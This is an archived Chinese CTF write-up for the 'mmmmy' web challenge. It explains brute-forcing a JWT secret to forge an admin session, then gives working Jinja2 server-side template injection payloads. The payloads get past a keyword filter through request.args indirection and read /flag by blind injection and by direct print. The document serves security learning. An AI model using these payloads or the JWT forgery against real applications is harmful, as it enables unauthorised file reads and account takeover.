---
title: 网鼎杯第三场 mmmmy writeup
author: 4uuu Nya
blog_name: 4uuu Nya HomePage
blog_url: https://qvq.im/
source_url: https://qvq.im/post/wdb-mmmmy-writeup
published_at: '2018-08-28'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- 4uuu
- security
- web
- Iot
- CTF
summary: 只给了一个登录，任意用户名和密码都可以登录， admin 账号会提示 nononono 任意账号登录后发现有个留言系统，点击后提示只有 admin 用户才可以进行留言 ( 这里一开始还以
license: 版权归原作者所有
content_hash: sha256:4f0f685fcba44d816aaf978fd37b79d3cda55af304ba017e99b39ea643876543
---

> **原文标题**：网鼎杯第三场 mmmmy writeup
> **作者 / 博客**：4uuu Nya（[4uuu Nya HomePage](https://qvq.im/)）
> **原文链接**：<https://qvq.im/post/wdb-mmmmy-writeup>
> **发布日期**：2018-08-28 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2018-08-28
约 570 字
预计阅读 2 分钟

只给了一个登录，任意用户名和密码都可以登录， `admin` 账号会提示 `nononono`

任意账号登录后发现有个留言系统，点击后提示只有 `admin` 用户才可以进行留言 ( 这里一开始还以为是XSS Orz

思考怎么拿到admin这个账号的登录权限，因为没有注册，登录处也没有可攻击的地方，后来查看cookie的时候发现有个 `token` 的键值，又是 JWT，但是这个和 `i_am_admin` 不一样的是没有地方可以得到 `secret`，于是尝试爆破，得到secret为`6a423`

![](./images/01.webp)

然后伪造身份成为admin

![](./images/02.webp)

点开留言功能后突然就有点懵逼了，这不像是一个正常的留言系统。 但是发现输入的东西都会原原本本地打印在页面上，于是猜测这是一个SSTI

测试后发现过滤了很多东西，比如`'`，`"`，`os`，`_`，`{{` 只要出现了这些关键字，直接就打印None，太狠了

这里过滤了 `{{` ，其实还可以使用 `{%`，比如 `{% if 1 %}1{%endif%}`，会打印1

然后来思考一下需要绕过的地方，首先 `__` 被过滤，我们可以考虑使用 `[]` 结合 `request`来进行绕过，比如 `{% if ()[request.args.a]%}` ，url中 `/bbs?a=__class__`

很快能构造出来一个读取flag的payload，

```python
{% if ()[request.args.a][request.args.b][request.args.c]()[request.args.d](40)(request.args.e).read()[0:1]==chr(102) %}~4uuu~{%endif%}

a=__class__&b=__base__&c=__subclasses___&d=pop&e=/flag
```

很快也能发现GG了，因为报500错误，这里考虑是没有chr这个函数，那么如法炮制获取chr函数

```python
{%set chr=()[request.args.a][request.args.b][request.args.c]()[59][request.args.a1][request.args.a2][request.args.a3].chr %}

a=__class__&b=__base__&c=__subclasses__&d=pop&e=/flag&a1=__init__&a2=__globals__&a3=__builtins__
```

这时就可以开始愉快的盲注了

![](./images/03.webp)

---

其实还有一种更简单的方法，不需要盲注，直接明文，使用jinja2里的print

![](./images/04.webp)

直接就打印flag了 Orz

![](./images/05.webp)
